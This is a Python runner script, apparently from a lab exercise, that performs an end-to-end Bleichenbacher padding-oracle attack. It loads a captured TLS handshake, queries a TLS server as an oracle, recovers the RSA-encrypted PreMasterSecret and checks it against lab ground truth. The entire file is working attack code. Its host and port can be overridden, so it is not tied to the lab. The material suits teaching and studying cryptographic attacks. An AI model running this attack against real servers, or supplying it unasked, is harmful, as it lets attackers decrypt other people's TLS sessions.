"""End-to-end Bleichenbacher attack runner.

Reads a captured handshake (see `capture.py`), opens a fresh TLS oracle
against the lab server, runs the attack, and prints the recovered
PreMasterSecret. When the capture file also includes the ground-truth
plaintext (it does, in this lab), the runner verifies that the recovered
value matches and exits non-zero on mismatch.

Usage:

    python -m attacker_scripts.run captures/handshake.json
"""

from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path

from . import bleichenbacher, pkcs1
from .oracle import TLSOracle


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("capture", type=Path, help="JSON capture produced by capture.py")
    ap.add_argument("--host", default=None, help="override host from capture")
    ap.add_argument("--port", default=None, type=int, help="override port from capture")
    args = ap.parse_args()

    with args.capture.open() as fh:
        cap = json.load(fh)

    n = int(cap["modulus_n_hex"], 16)
    e = int(cap["exponent_e"])
    c = int(cap["ciphertext_hex"], 16)
    k = cap["modulus_byte_length"]
    host = args.host or cap.get("host", "localhost")
    port = args.port or cap.get("port", 4443)

    oracle = TLSOracle(host=host, port=port, modulus_byte_length=k)

    print(f"target:       {host}:{port}")
    print(f"modulus size: {n.bit_length()} bits")
    print(f"ciphertext:   {len(cap['ciphertext_hex']) // 2} bytes")
    print()
    print("starting attack — this can take a while.")
    print()

    start = time.monotonic()
    last_log = start

    def progress(iteration, num_intervals, log2_remaining):
        nonlocal last_log
        now = time.monotonic()
        if now - last_log >= 5.0:
            elapsed = int(now - start)
            print(
                f"  [{elapsed:>4}s] iter={iteration:<6} "
                f"intervals={num_intervals} "
                f"log2_remaining={log2_remaining:<4} "
                f"queries={oracle.queries}",
                flush=True,
            )
            last_log = now

    m = bleichenbacher.attack(c, n, e, oracle, progress=progress)
    elapsed = time.monotonic() - start

    em_recovered = pkcs1.i2osp(m, k)
    if not pkcs1.is_pkcs1_v15_conforming(em_recovered):
        print("recovered plaintext does NOT have valid PKCS#1 v1.5 padding — attack failed", file=sys.stderr)
        return 1
    sep = em_recovered.index(b"\x00", 2)
    pms_recovered = em_recovered[sep + 1 :]

    print()
    print(f"attack finished in {elapsed:.1f}s with {oracle.queries} oracle queries")
    print(f"recovered PreMasterSecret ({len(pms_recovered)} bytes):")
    print(f"  {pms_recovered.hex()}")

    expected_hex = cap.get("plaintext_pms_hex")
    if expected_hex is not None:
        if pms_recovered.hex() == expected_hex:
            print()
            print("MATCH — recovered PMS equals the captured plaintext.")
            return 0
        else:
            print()
            print("MISMATCH — recovered PMS does not equal the captured plaintext.", file=sys.stderr)
            print(f"  expected: {expected_hex}", file=sys.stderr)
            return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
